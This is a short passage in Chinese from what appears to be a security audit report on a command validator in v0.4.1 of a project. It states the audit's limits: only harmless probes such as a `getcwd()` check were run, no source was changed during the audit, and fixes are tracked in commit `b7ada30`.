- 本次审计未对真实外部服务、真实破坏性操作进行攻击验证；动态探针仅调用 `CommandValidator::validate` 并观察其是否会产生“需确认的问题/风险”，Python 表达式本身只运行了无害的 `getcwd()` 验证。
- 报告基于 2026-12-27 工作区中的 v0.4.1 代码；修复后建议重新跑探针与回归用例。
- 审计与报告初稿阶段未修改任何项目源码；后续修复见顶部「修复状态」，对应提交为 `b7ada30`。